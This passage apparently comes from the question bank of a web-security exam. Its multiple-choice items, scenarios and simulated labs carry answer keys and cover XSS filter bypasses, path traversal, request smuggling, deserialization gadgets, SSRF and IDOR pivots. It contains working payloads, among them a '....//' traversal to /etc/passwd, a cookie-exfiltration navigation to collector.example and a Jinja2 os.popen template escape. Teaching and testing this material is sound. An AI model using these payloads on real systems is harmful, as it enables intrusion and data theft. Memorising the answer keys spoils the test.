          "The tell-tale is the prefixed method: the victim's GET became XGET, meaning one byte of YOUR request survived past where the other layer thought the body ended. The edge read exactly the 6 bytes declared by Content-Length, forwarding everything; the TE-preferring backend ended the body at the chunked terminator 0\\r\\n\\r\\n, leaving the trailing X queued on the connection. CL at the edge + TE at the backend is by definition CL.TE. Time-based detection (a half-open smuggled request making the backend wait) confirms it without a victim.",
      },
    },
    // ---- Q20 script-stripping filter bypass (ported) ----
    {
      idx: 20,
      type: "mcq",
      domain: "XSS & Client-Side Chains",
      points: 10,
      prompt:
        "A search page reflects your input raw into the HTML body after running this guard:\n\n" +
        "input = input.replace(/script/gi, \"\");   // then render raw\n\n" +
        "Which input produces a LIVE <script> element after the filter runs?",
      options: [
        "<scrscriptipt>alert(1)</scrscriptipt>",
        "<script>alert(1)</script>",
        "<<ssccrriipptt>>alert(1)<<//ssccrriipptt>>",
        "&lt;script&gt;alert(1)&lt;/script&gt;",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "The global replace strips the inner 'script' from 'scrscriptipt', and what re-joins around the hole is exactly s-c-r + ipt: <script> — the classic nested-substring bypass of non-recursive filters. The plain script tag is deleted to <>alert(1)</>, the doubled-letters version contains no contiguous 'script' but also never forms one, and HTML entities stay encoded unless the page decodes them. Blacklists delete nouns; attackers just spell around the hole. (Ported from the earlier RED-201 practical and hardened into a filter-reasoning question.)",
      },
    },
    // ---- Q21 refresh token rotation ----
    {
      idx: 21,
      type: "mcq",
      domain: "JWT / OAuth / SSO",
      points: 10,
      prompt:
        "An OAuth server issues 15-minute access tokens and rotating refresh tokens with reuse detection: presenting an already-rotated refresh token instantly revokes the entire token family. What specific attack does reuse detection catch?",
      options: [
        "A stolen refresh token being replayed after the legitimate client already rotated it — the replay proves the token leaked, and the server kills the family before the thief can keep refreshing.",
        "The same access token being pasted into two browser tabs by the legitimate user.",
        "Offline brute force of the access token's HMAC signature.",
        "Cross-site request forgery against the authorization endpoint when state is omitted.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Rotation makes every refresh token single-use; if the server ever sees one used twice, two parties must hold it — the legitimate client and the thief — so revoking the whole family (all tokens descended from the original grant) contains the breach. Access tokens can be used anywhere any number of times by design, signature brute force is infeasible, and CSRF belongs to the state parameter. This is the exact pattern recommended in OAuth 2.1 drafts and implemented by mature IdPs.",
      },
    },
    // ---- Q22 SCENARIO non-recursive traversal ----
    {
      idx: 22,
      type: "scenario",
      domain: "File Upload & Path Traversal",
      points: 20,
      prompt: "HANDS-ON — Bypass the traversal sanitizer and read /etc/passwd.",
      scenario: {
        brief:
          "A document portal proxies downloads through a PHP handler that prefixes a storage base directory and 'cleans' your path by deleting ../ sequences. Your first probe shows the filter doing exactly what the code says — and leaving exactly the right hole.",
        artifacts: [
          {
            name: "download.php",
            body:
              "<?php\n" +
              "function clean($p) { return str_replace('../', '', $p); }\n" +
              "$f = '/var/www/files/' . clean($_GET['file']);\n" +
              "header('Content-Type: text/plain');\n" +
              "readfile($f);",
          },
          {
            name: "your probe",
            body:
              "GET /download.php?file=../../etc/passwd\n\n" +
              "→ readfile(/var/www/files/etc/passwd): failed to open stream: No such file\n" +
              "(both '../' sequences were deleted — 'etc/passwd' remained)",
          },
          {
            name: "directory layout",
            body: "/var/www/files/  (the base directory — three levels below /)",
          },
        ],
        task:
          "Craft the exact file parameter value that survives the filter yet resolves to /etc/passwd. Submit only the query-string value.",
        format: "One line, the raw value of file= (dots, slashes, no URL encoding).",
      },
      answer: {
        type: "input",
        accepted: [
          "....//....//....//etc/passwd",
          "..././..././..././etc/passwd",
          "....//....//....//./etc/passwd",
          "..././..././.../././etc/passwd",
        ],
        explain:
          "str_replace is not recursive: in '....//' the inner '../' is deleted, leaving '..' + '/' — a working traversal sequence assembled AFTER filtering. Chaining three of them (....//....//....//) climbs from /var/www/files back to / and lands on etc/passwd. The variant ..././ relies on the same trick (the '../' inside '..././' is stripped, rejoining into '../'). The robust fix is rejecting any path whose canonicalized form leaves the base — realpath() prefix checks — never deleting sequences and hoping.",
      },
    },
    // ---- Q23 Rails Marshal -> JSON ----
    {
      idx: 23,
      type: "mcq",
      domain: "Deserialization",
      points: 10,
      prompt:
        "Rails 5.2 switched the default session cookie serializer from Marshal to JSON. Why was a data-format change treated as a security boundary?",
      options: [
        "Signed cookies prove integrity, not secrecy — if SECRET_KEY_BASE leaks, a Marshal payload can be crafted and signed, and unserializing attacker-controlled Ruby objects is RCE via public gadget chains; JSON is inert data.",
        "Marshal serialization was measurably slower for large session hashes.",
        "Cookies exceeded the 4KB limit because Marshal adds Base64 padding overhead.",
        "JSON serialization enables per-user encryption by default in Rails 5.2.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Marshal.load on attacker data is arbitrary object graph construction — with Rails' own classes plus bundled gems providing gadgets, a known secret (leaked .git, .env, etc.) converts directly into code execution. Rails even shipped :hybrid mode just to migrate old cookies safely before locking to :json. The general rule stands for every stack: signatures authenticate, they never make dangerous deserialization safe. Only inert formats (JSON/protobuf-style) are acceptable for data that crosses a trust boundary.",
      },
    },
    // ---- Q24 HTTP parameter pollution ----
    {
      idx: 24,
      type: "mcq",
      domain: "API Security",
      points: 10,
      prompt:
        "A WAF rule blocks any request whose role parameter is not 'user'. The WAF inspector evaluates the FIRST occurrence of a parameter; the PHP backend takes the LAST. Which request sneaks role=admin to the application?",
      options: [
        "GET /api/orders?role=user&role=admin — the WAF validates the first value while PHP's parser keeps the last, so the app runs with role=admin (HTTP parameter pollution).",
        "GET /api/orders?role=admin — sent directly, because the WAF only inspects POST bodies.",
        "GET /api/orders?role=user%26role=admin — the encoded ampersand makes PHP see a single parameter containing both values, which compares equal to 'admin'.",
        "GET /api/orders?Role=admin — PHP treats parameter names case-insensitively, so the WAF's role check misses the variant.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Duplicate parameters are legal HTTP, and every layer resolves them differently: WAFs often take the first, PHP and ASP.NET variants take the last (or join them). That disagreement is the vulnerability class Caio Peroza named HTTP Parameter Pollution — the security layer and the application literally read different requests. Defenses: reject duplicates at the edge, and normalize parameters once before validation. The encoded ampersand produces a literal string 'user&role=admin' (not admin), and PHP GET keys are case-sensitive.",
      },
    },
    // ---- Q25 PRACTICAL Kaskade IDOR walk ----
    {
      idx: 25,
      type: "practical",
      domain: "API Security",
      points: 30,
      prompt: "PRACTICAL LAB — Walk the Kaskade Retail orders API for an authorization gap and follow it onto the internal fulfillment host.",
      practical: {
        brief:
          "You hold a low-privilege test account (user 88) on the Kaskade Retail orders API, which is fronted by an edge box you can reach over ssh. The API is bound to localhost on that edge, so you will probe it with simulated curl calls using your own key. Somewhere in the order range is an object you should never see — and it points at the internal backoffice estate.",
        task:
          "Enumerate the orders API with your test key, identify and fetch an order that does not belong to you, then pivot to the internal host referenced in that order and run the export tool to recover the sealed backoffice flag.",
        format: "rtd{snake_case_words}",
        env: {
          host: "api-edge",
          user: "tester",
          os: "Ubuntu 22.04 LTS",
          motd: "Kaskade Retail API edge - authorized assessment (simulation)",
          files: {
            "/home/tester/notes.md":
              "Kaskade Retail - orders API assessment (authorized).\n" +
              "Base URL: http://127.0.0.1:9000\n" +
              "Auth: X-Api-Key header (our test key is in /home/tester/token.txt)\n" +
              "Test account: user 88. Enumerate order objects and check for\n" +
              "authorization gaps - the edge access log may show interesting traffic.\n",
            "/home/tester/token.txt": "X-Api-Key: kaskade-test-88\n",
            "/home/tester/api-examples.sh":
              "#!/bin/sh\n" +
              "# from the onboarding docs:\n" +
              "#   curl http://127.0.0.1:9000/api/v1/orders -H 'X-Api-Key: kaskade-test-88'\n" +
              "#   curl http://127.0.0.1:9000/api/v1/orders/<id> -H 'X-Api-Key: kaskade-test-88'\n",
            "/var/log/kaskade/access.log":
              "10.10.2.31 - GET /api/v1/orders        200 (user 88)\n" +
              "10.10.2.44 - GET /api/v1/orders/1007   200 (user 1, backoffice)\n" +
              "10.10.2.31 - GET /api/v1/orders/1001   200 (user 88)\n",
          },
          commands: {
            "curl http://127.0.0.1:9000/api/v1/orders -H 'X-Api-Key: kaskade-test-88'":
              "{\"orders\":[\n" +
              "  {\"id\":1001,\"user\":88,\"total\":\"24.50\",\"status\":\"shipped\"},\n" +
              "  {\"id\":1002,\"user\":88,\"total\":\"61.00\",\"status\":\"processing\"},\n" +
              "  {\"id\":1003,\"user\":88,\"total\":\"12.75\",\"status\":\"shipped\"}\n" +
              "]}",
            "curl http://127.0.0.1:9000/api/v1/orders/1001 -H 'X-Api-Key: kaskade-test-88'":
              "{\"id\":1001,\"user\":88,\"total\":\"24.50\",\"items\":[\"Trail Grip\"],\"status\":\"shipped\"}",
            "curl http://127.0.0.1:9000/api/v1/orders/1007 -H 'X-Api-Key: kaskade-test-88'":
              "{\"id\":1007,\"user\":1,\"total\":\"8990.00\",\"items\":[\"Diamond Membership (lifetime)\"],\n" +
              " \"internal_note\":\"backoffice order - physical fulfillment handled on orders-internal (svc account), see /home/svc/maint.txt\"}",
          },
          systems: [
            {
              host: "orders-internal",
              user: "svc",
              os: "Ubuntu 22.04 LTS",
              motd: "orders-internal - fulfillment backend (svc)",
              files: {
                "/home/svc/maint.txt":
                  "Weekly maintenance runbook:\n" +
                  "  1. ssh svc@orders-internal (you are here)\n" +
                  "  2. run ./export.sh from /home/svc - prints the sealed backoffice record\n" +
                  "  3. file results under /home/svc/exports/\n",
                "/home/svc/exports/2025-03-31.log": "export ok - 1042 orders, 0 errors\n",
              },
              commands: {
                "./export.sh":
                  "running backoffice export ...\n" +
                  "export complete - sealed record: rtd{idor_walk_to_internal_orders_host}",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{idor_walk_to_internal_orders_host}"],
        explain:
          "The access log leaked that backoffice users fetch /api/v1/orders/1007 — replaying that path with your own low-privilege key returns another user's full order: a horizontal IDOR where the endpoint authenticates the caller but never checks object ownership. The order's internal note then points at the fulfillment host reachable over ssh, where the export runbook hands you the sealed record. IDOR chains like this — API enumeration to log leak to internal pivot — are among the highest-paying bounty classes precisely because every layer trusted the one before it.",
      },
    },
    // ---- Q26 session fixation ----
    {
      idx: 26,
      type: "mcq",
      domain: "Authentication & Session Attacks",
      points: 10,
      prompt:
        "Auditing a PHP login flow:\n\n" +
        "session_start();\n" +
        "if ($_SERVER['REQUEST_METHOD'] === 'POST') {\n" +
        "    if (users_verify($_POST['u'], $_POST['p'])) {\n" +
        "        $_SESSION['uid'] = users_id($_POST['u']);   // ← no rotation\n" +
        "        header('Location: /home'); exit;\n" +
        "    }\n" +
        "}\n\n" +
        "What is the exploitable flaw?",
      options: [
        "Session fixation: the attacker seeds or learns a pre-auth session ID (cookie toss, plain-HTTP link), the victim authenticates with that same SID, and because the ID is never rotated, the attacker's known SID is now fully authenticated as the victim.",
        "The session ID is predictable because PHP uses MD5 for generation.",
        "Expired sessions are resurrected from the shared /tmp session store.",
        "The Location header leaks the session cookie through the Referer header.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Authentication must always re-key the session: session_regenerate_id(true) at privilege change is mandatory. Without it, any way of planting or observing a pre-auth session identifier — subdomain cookie tossing, a link over HTTP, an XSS-less shared device — becomes account takeover, because the identifier survives the login that should have invalidated it. PHP session IDs are strong random by default, which is exactly why fixation (reusing a known ID) is the flaw, not prediction.",
      },
    },
    // ---- Q27 anti-stuffing controls (multi) ----
    {
      idx: 27,
      type: "multi",
      domain: "Authentication & Session Attacks",
      points: 10,
      prompt:
        "Which controls genuinely blunt large-scale password attacks against your login endpoint? (Choose THREE.)",
      options: [
        "Adaptive rate limiting keyed on both the account and the source (IP/subnet/ASN), so spray patterns trip limits without locking individual users out.",
        "Forced 90-day password rotation — it guarantees fresh, guessable password cycles every quarter.",
        "Screening new and changed passwords against known-breached corpora, so commonly sprayed passwords are rejected at the door.",
        "Phishing-resistant MFA (WebAuthn/passkeys), so a valid password alone no longer equals access.",
        "Knowledge-based security questions — mother's maiden name is stable, memorable and OSIM-resistant.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 3],
        explain:
          "Dual-key rate limiting catches spraying without the DoS side effect of per-account lockouts, breached-password screening removes the most-sprayed secrets from the pool entirely, and WebAuthn MFA means a password compromise is no longer account compromise. Forced rotation is explicitly discouraged by NIST SP 800-63B — users cycle predictable variants — and security questions are a recovery backdoor that OSINT defeats in minutes.",
      },
    },
    // ---- Q28 TE.TE obfuscation ----
    {
      idx: 28,
      type: "mcq",
      domain: "SSRF & Request Smuggling",
      points: 10,
      prompt:
        "Both tiers of a deployment claim to honor Transfer-Encoding, but they disagree about which header is valid — the edge reads the FIRST Transfer-Encoding header, the backend the LAST. From James Kettle's desync catalogue, which pair triggers a TE.TE desync?",
      options: [
        "Transfer-Encoding: xchunked followed by Transfer-Encoding: chunked — the edge rejects 'xchunked' as unknown framing (falls back to Content-Length) while the backend honors the second, real chunked header.",
        "Transfer-Encoding: chunked sent twice — both layers parse the same framing, so requests stay aligned.",
        "Content-Length: 6 with an empty body — a plain protocol error, not a desync primitive.",
        "Connection: keep-alive together with Content-Length: 0 — the connection closes cleanly before any disagreement.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "TE.TE is exactly this: both servers speak chunked, but one of them can be made to treat a malformed or obfuscated duplicate as invalid, so it silently falls back to the other framing. Kettle's catalogue lists obfuscations like 'xchunked', adding a tab before the colon, or 'Transfer-Encoding: chunked\\n chunked' — any of them splits the two parsers' opinions. The result is the same queue-poisoning primitive as CL.TE; only the trigger differs. Identical duplicate headers produce identical opinions, which is the point of the distractor.",
      },
    },
    // ---- Q29 SCENARIO Commons-Collections gadget ----
    {
      idx: 29,
      type: "scenario",
      domain: "Deserialization",
      points: 20,
      prompt: "HANDS-ON — Identify the gadget class that weaponizes an unfiltered Java readObject().",
      scenario: {
        brief:
          "A travel-booking portal persists a UI state blob that the server hands straight to ObjectInputStream. You have captured a previous benign blob and decoded the head of a malicious one circulating in a red-team writeup of this stack. Identify the exact gadget class an attacker would plant in the object graph.",
        artifacts: [
          {
            name: "pom.xml (dependency excerpt)",
            body:
              "<dependency>\n" +
              "  <groupId>commons-collections</groupId>\n" +
              "  <artifactId>commons-collections</artifactId>\n" +
              "  <version>3.1</version>\n" +
              "</dependency>",
          },
          {
            name: "state endpoint",
            body:
              "byte[] blob = Base64.getDecoder().decode(req.getParameter(\"state\"));\n" +
              "Object o = new ObjectInputStream(new ByteArrayInputStream(blob)).readObject();\n" +
              "// no ObjectInputFilter, no allowlist, no class of ours is ever invoked directly",
          },
          {
            name: "decoded malicious blob (strings output)",
            body:
              "$ strings state.bin | head\n" +
              "org.apache.commons.collections.functors.?????????????????\n" +
              "org.apache.commons.collections.functors.ChainedTransformer\n" +
              "org.apache.commons.collections.map.LazyMap\n" +
              "java.lang.Runtime",
          },
        ],
        task:
          "The strings dump redacted the key class name. From the dependency, the chain classes around it and your gadget-chain knowledge, name the Commons-Collections class whose instances turn the surrounding chain into reflective Runtime.exec — the class ysoserial's CommonsCollections payloads center on. Submit the short or fully-qualified class name.",
        format: "Class name only (case-insensitive), e.g. SomeTransformer or org.example.SomeTransformer.",
      },
      answer: {
        type: "input",
        accepted: [
          "invokertransformer",
          "org.apache.commons.collections.functors.invokertransformer",
        ],
        explain:
          "InvokerTransformer wraps a single reflective method call: transform(input) invokes the constructor-supplied method name on the input object. ChainedTransformer sequences ConstantTransformer(Runtime.class) -> InvokerTransformer(getRuntime) -> InvokerTransformer(exec) -> ... and LazyMap/TrAXTrigger-style triggers fire the chain when the map is touched during deserialization — readObject() runs the whole graph without a single application class being called. This is why 'none of OUR classes do anything dangerous' is meaningless: the gadgets live in the libraries on the classpath, and the only real fixes are JEP 290 allowlisting or dropping native Java serialization.",
      },
    },
    // ---- Q30 rounding-down billing ----
    {
      idx: 30,
      type: "mcq",
      domain: "Business Logic Abuse",
      points: 10,
      prompt:
        "A payment microservice computes the charge like this:\n\n" +
        "const totalCents = items.reduce((s, i) => s + i.priceCents * i.qty, 0);\n" +
        "const chargeUsd = Math.floor(totalCents / 100);      // gateway takes whole dollars\n" +
        "await gateway.charge(req.user, chargeUsd);\n" +
        "await fulfill(items);\n\n" +
        "Which order is the most direct abuse of this code?",
      options: [
        "One item at $0.99 — totalCents is 99, floor(99/100) is 0, so the gateway is called with a $0.00 charge while fulfillment still ships the item.",
        "One item at $1.00 — floor(100/100) is 1, so the charge is correct.",
        "Three items at $0.50 each — floor(150/100) is 1, so the store overcharges by $0.50.",
        "Any quantity — Math.floor throws a TypeError on non-integer division.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Truncating to whole dollars lets sub-dollar carts charge zero: 99 cents floors to $0.00, and fulfillment runs on the same items. The bug class is unit confusion plus rounding-down at a money boundary; the fix is charging in the smallest currency unit (cents) with no intermediate floor. The $1.00 option is the honest case, three-at-$0.50 still charges under the true total ($1.50 charged as $1), and Math.floor never throws — it is exact for every finite input.",
      },
    },
    // ---- Q31 CSP navigation exfil ----
    {
      idx: 31,
      type: "mcq",
      domain: "XSS & Client-Side Chains",
      points: 10,
      prompt:
        "You achieved HTML/JS injection in a page guarded by:\n\n" +
        "Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-r4nd';\n" +
        "    img-src 'self'; connect-src 'self'; object-src 'none'\n\n" +
        "Your inline script dies (no nonce). Which channel still exfiltrates document.cookie to your server?",
      options: [
        "Top-level navigation: location = 'https://collector.example/#' + document.cookie — no CSP directive constrains script-initiated navigations.",
        "fetch('https://collector.example/' + document.cookie) — CORS will let the request through because it is a simple GET.",
        "new WebSocket('wss://collector.example/') — CSP has no directive covering WebSockets.",
        "<img src='https://collector.example/c'> — image loads are exempt from CSP in all modern browsers.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "CSP governs loads and connections (default-src sets connect-src/img-src to 'self'), form submissions (form-action) and framing (frame-ancestors) — but it does not stop a script from navigating the page itself. location-based exfil rides the navigation, which is why dangling markup and navigation channels matter even under strict CSP. fetch and WebSocket both fall under connect-src and are blocked; cross-origin images are blocked by img-src 'self'. (The cookie must of course not be HttpOnly for any of this to matter.)",
      },
    },
    // ---- Q32 Spring4Shell mechanics ----
    {
      idx: 32,
      type: "mcq",
      domain: "CMS & Framework Exploitation",
      points: 10,
      prompt:
        "You are reporting CVE-2022-22965 (Spring4Shell) against a Spring MVC app. Which statement correctly describes why it is exploitable?",
      options: [
        "Spring's data binder walks property paths like class.module.classLoader.resources.context — on JDK 9+ the class.module bridge reaches the Tomcat ClassLoader, and writing to its resources (access log valve pattern/suffix) yields RCE; it needs JDK9+ and a WAR deployment on Tomcat.",
        "A flaw in Spring Security's CORS filter lets attackers set arbitrary response headers on the victim's session.",
        "Jackson polymorphic deserialization in Spring Boot Actuator endpoints executes gadget chains from request bodies.",
        "Log injection in spring-boot-starter-logging escalates to RCE via crafted JNDI strings in log files.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Spring4Shell is a data-binding flaw: the binder follows nested getters/setters, and while class.classLoader was blocked long ago, JDK 9 re-exposed it through class.module.classLoader. From there the Tomcat WebappClassLoader's pipeline (notably the AccessLogValve) becomes writable — pattern, suffix and directory produce a JSP shell written into the webroot. The JDK version and packaging (WAR on Tomcat) requirements are why so many Spring apps were scanned but few exploited; Spring Boot's embedded Tomcat with default settings was largely resilient.",
      },
    },
    // ---- Q33 phar:// stream gadget ----
    {
      idx: 33,
      type: "mcq",
      domain: "Deserialization",
      points: 10,
      prompt:
        "A thumbnailer exposes:\n\n" +
        "// /thumb.php\n" +
        "$p = $_GET['img'];\n" +
        "if (file_exists($p)) {           // ← user path into a filesystem function\n" +
        "    header('Content-Type: image/png');\n" +
        "    readfile($p);\n" +
        "}\n\n" +
        "You can upload a real PNG to /files/ (extension checked, no code inside). How do you reach code execution?",
      options: [
        "Craft a phar polyglot — a valid PNG whose phar metadata contains a serialized PHP object graph — then request ?img=phar://files/poc.png: file_exists() on a phar:// stream unserializes the phar's metadata, triggering your POP chain without the file ever being executed as PHP.",
        "Rename the upload to thumb.php.exe — Apache executes unknown extensions as CGI binaries.",
        "Race file_exists() against readfile() to swap the file between check and use.",
        "Overflow file_exists() with a path longer than 4096 bytes to corrupt the stack.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "PHP's phar:// wrapper parses the archive's metadata — serialized with PHP's object format — whenever ANY filesystem function touches it: file_exists, file_get_contents, getimagesize, all of them. The upload only needs a valid image header to pass content checks, the payload rides in the phar metadata, and a single POP gadget in the vendor tree (or a custom class with a destructor) completes the chain. Mitigations: phar.readonly in production builds, avoiding unserialize everywhere, and validating that paths are real local files before any stream wrapper sees them.",
      },
    },
    // ---- Q34 divergent API versions ----
    {
      idx: 34,
      type: "mcq",
      domain: "API Security",
      points: 10,
      prompt:
        "Two requests against the same deployment, five minutes apart:\n\n" +
        "GET /api/v2/admin/users/88 → 403 Forbidden (authorization middleware, patched 2025-02)\n" +
        "GET /api/v1/admin/users/88 → 200 OK (full PII object returned)\n\n" +
        "What is the root cause and the correct fix?",
      options: [
        "Parallel API versions with divergent middleware: the v1 route kept the pre-fix authorization stack — old versions must be retired (or share one policy implementation) the moment a security fix lands.",
        "The v2 endpoint sits behind a WAF rule that v1 lacks; replicate the rule to v1.",
        "The client is replaying a cached v2 token against v1, bypassing the claims check.",
        "v1 is a read-only replica, so the data it returns is by definition less sensitive.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Every accepted API version is a promise to keep its security posture identical — and every version doubles the middleware you must patch. The fix is a hard rule: a security fix is shipped to all live versions atomically (or the vulnerable version is killed at the gateway). WAF rules and token quirks treat symptoms; replica data is still PII. Bounty hunters specifically walk every /vN/ prefix after a disclosed patch, because the old route is so often forgotten.",
      },
    },
    // ---- Q35 PRACTICAL SSRF pivot to admin core ----
    {
      idx: 35,
      type: "practical",
      domain: "SSRF & Request Smuggling",
      points: 30,
      prompt: "PRACTICAL LAB — Chain an avatar-importer SSRF into the internal admin estate and recover the flag from the operator core.",
      practical: {
        brief:
          "Terra Nord's travel platform exposes a profile-picture importer that fetches URLs you supply. The importer runs on a jump workstation you control, the app answers on localhost, and the internal admin network (10.10.5.0/24) is unreachable to you directly — but the importer can reach it. Old engagement notes suggest the operator console lives on .20, and an admin core host accepts ssh from this workstation.",
        task:
          "Abuse the importer's fetch endpoint to reach the internal admin console, learn where the engagement flag is held, pivot over ssh to the admin core host, and use its sudo rule to read the flag file.",
        format: "rtd{snake_case_words}",
        env: {
          host: "jumphost-web",
          user: "pentest",
          os: "Ubuntu 22.04 LTS",
          motd: "Terra Nord jump workstation - authorized assessment (simulation)",
          files: {
            "/home/pentest/brief.md":
              "Terra Nord travel platform - authorized assessment.\n" +
              "The profile-picture importer is at http://127.0.0.1:8000/fetch and takes ?url=.\n" +
              "Internal range: 10.10.5.0/24 (admin estate). Old notes mention an\n" +
              "operator console on .20. The jump host admin-core accepts ssh\n" +
              "(svcadmin@admin-core) from this workstation.\n",
            "/home/pentest/.bash_history":
              "curl http://127.0.0.1:8000/\n" +
              "curl http://127.0.0.1:8000/fetch?url=http://127.0.0.1:8000/robots.txt\n" +
              "curl http://127.0.0.1:8000/fetch?url=http://10.10.5.20/\n",
            "/home/pentest/scope.txt":
              "Terra Nord authorized assessment - 2025-Q2.\n" +
              "In scope: jumphost-web (this box), the Wanderlust importer app,\n" +
              "and the internal admin estate 10.10.5.0/24 reached via the importer.\n" +
              "Out of scope: production booking DB, partner APIs, physical offices.\n",
            "/etc/pentest/importer.conf":
              "# wanderlust avatar importer (assessment copy)\n" +
              "BIND=127.0.0.1:8000\n" +
              "FETCH_TIMEOUT=5s\n" +
              "MAX_REDIRECTS=3\n" +
              "ALLOWED_SCHEMES=http,https\n" +
              "DNS_PINNING_CHECK=off     # TODO: enable rebinding protection before prod\n" +
              "# NOTE: the importer runs on a host with routes into the admin VLAN.\n",
            "/var/log/importer/fetch.log":
              "2025-04-04 08:12:01 fetch ok  url=http://127.0.0.1:8000/robots.txt\n" +
              "2025-04-04 08:12:31 fetch ok  url=https://cdn.terranord.example/avatars/default.png\n" +
              "2025-04-04 09:02:44 fetch ok  url=http://10.10.5.20/ (operator console)\n" +
              "2025-04-04 09:03:02 fetch ok  url=http://10.10.5.20/admin/ (dashboard)\n",
            "/home/pentest/checklist.md":
              "SSRF chain checklist (from the last engagement):\n" +
              "1. baseline: curl http://127.0.0.1:8000/\n" +
              "2. confirm the fetch proxy with a self-referencing robots.txt fetch\n" +
              "3. walk the internal estate through ?url= (10.10.5.20 first)\n" +
              "4. anything that mentions ssh, sudo or flag custody is the pivot - use it\n",
          },
          commands: {
            "curl http://127.0.0.1:8000/":
              "<html><body><h1>Terra Nord - Wanderlust Engine</h1>\n<p>Import your avatar: /fetch?url=&lt;image url&gt;</p></body></html>",
            "curl http://127.0.0.1:8000/fetch?url=http://127.0.0.1:8000/robots.txt":
              "User-agent: *\nDisallow: /fetch\nDisallow: /admin\n",
            "curl http://127.0.0.1:8000/fetch?url=http://10.10.5.20/":
              "<html><head><title>Terra Nord Operator Console</title></head>\n<body><h1>Operator Console</h1><a href=\"/admin/\">Admin dashboard</a></body></html>\n<!-- fetched via SSRF: internal host 10.10.5.20 reached -->",
            "curl http://127.0.0.1:8000/fetch?url=http://10.10.5.20/admin/":
              "Terra Nord Admin - operators only.\nFlag custody: moved to host admin-core, file /root/ssrf_flag.txt\n(ops rule: svcadmin may sudo cat /root/*)\n",
            "curl http://127.0.0.1:8000/fetch?url=http://10.10.5.20/robots.txt":
              "User-agent: *\nDisallow: /admin/\n# operator console - internal use only\n",
          },
          systems: [
            {
              host: "admin-core",
              user: "svcadmin",
              os: "Ubuntu 22.04 LTS",
              motd: "admin-core - operator host (svcadmin)",
              files: {
                "/home/svcadmin/README.txt":
                  "admin-core - operator notes\n" +
                  "- flag custody: /root/ssrf_flag.txt (root-owned)\n" +
                  "- sudo rule for svcadmin: sudo cat /root/ssrf_flag.txt is permitted\n" +
                  "- weekly rotation of the admin token happens on mondays\n",
              },
              commands: {
                "sudo cat /root/ssrf_flag.txt": "rtd{ssrf_pivot_to_admin_core}",
              },
            },
          ],
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{ssrf_pivot_to_admin_core}"],
        explain:
          "The importer fetches arbitrary URLs, so ?url= turns it into a proxy into 10.10.5.0/24: first the operator console index, then the admin dashboard, which discloses that the flag moved to the admin-core host. From there it is classic post-exploitation — ssh to admin-core as svcadmin, read the operator notes, and use the sudo rule (sudo cat /root/ssrf_flag.txt) to read the root-owned file. SSRF is rarely the end of the chain: it is a network-positioning bug, and its value is what it lets you REACH.",
      },
    },
    // ---- Q36 SSTI engine fingerprint ----
    {
      idx: 36,
      type: "mcq",
      domain: "Injection Mastery",
      points: 10,
      prompt:
        "You inject {{7*'7'}} into a feedback form and the page renders 7777777. What does this tell you, and why?",
      options: [
        "Jinja2 (Python): the expression evaluates as int * str, and Python repeats the string seven times — Twig/PHP would coerce to numbers and return 49, so this is a reliable engine fingerprint before you pick a sandbox-escape payload.",
        "Twig, because Twig repeats strings on multiplication the same way Python does.",
        "Handlebars, which evaluates arithmetic inside {{ }} by default.",
        "Mustache, whose templates are logic-full and support operators.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Type-coercion differences are the cheapest engine fingerprint available: Python's int*str concatenates ('7' seven times), PHP/Twig's numeric coercion yields 49, and Ruby's ERB would echo the expression literally. Knowing the engine first matters because the escape payload differs completely — Jinja2 wants object graph walking ({{ cycler.__init__.__globals__.os.popen('id').read() }}), Twig wants _self.env, and Java template engines want reflection or model access. Fingerprint, then escalate.",
      },
    },
    // ---- Q37 safe deserialization patterns (multi) ----
    {
      idx: 37,
      type: "multi",
      domain: "Deserialization",
      points: 10,
      prompt:
        "A design review for a new inter-service channel. Which patterns genuinely prevent deserialization attacks on data crossing a trust boundary? (Choose THREE.)",
      options: [
        "Ship JSON (or another inert, schema-validated data format) instead of a native object-serialization format.",
        "If native formats are unavoidable, deserialize with an explicit class allowlist — PHP allowed_classes, Java ObjectInputFilter patterns, .NET SerializationBinder.",
        "Base64-encode the serialized blob so attackers cannot read or forge it.",
        "Bind every serialized blob to its issuer with a keyed MAC (and version the format so old blobs can be retired).",
        "Compress payloads with gzip — compressed streams cannot carry gadget chains.",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 3],
        explain:
          "Inert formats remove the execution semantics entirely; allowlists constrain what the stream may materialize; and MAC-binding (plus versioning) stops forged or replayed blobs at the door. Base64 is an encoding, not a secret — it hides nothing from an attacker and adds zero integrity. Gzip changes bytes on the wire, not what the deserializer reconstructs after decompression. Defense in depth here means removing execution, constraining classes, and authenticating provenance.",
      },
    },
    // ---- Q38 remember-me md5 ----
    {
      idx: 38,
      type: "mcq",
      domain: "Authentication & Session Attacks",
      points: 10,
      prompt:
        "An app implements remember-me like this:\n\n" +
        "app.post('/login', (req, res) => {\n" +
        "  if (checkCreds(req.body)) {\n" +
        "    res.cookie('remember', md5(req.body.user), { maxAge: 2592000000 });\n" +
        "  }\n" +
        "});\n" +
        "app.use((req, res, next) => {\n" +
        "  const u = users.findByRemember(req.cookies.remember);\n" +
        "  if (u) req.session.uid = u.id;      // silent authentication\n" +
        "  next();\n" +
        "});\n\n" +
        "What is the impact?",
      options: [
        "Total authentication bypass: the remember value is a pure function of the username — anyone who can compute md5('admin') can set the cookie and be silently authenticated as any user, no credentials needed.",
        "Limited to the attacker's own account, because md5 is a one-way function.",
        "Safe in practice, because the cookie is salted per session server-side.",
        "The 30-day maxAge makes online brute force of the md5 infeasible.",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
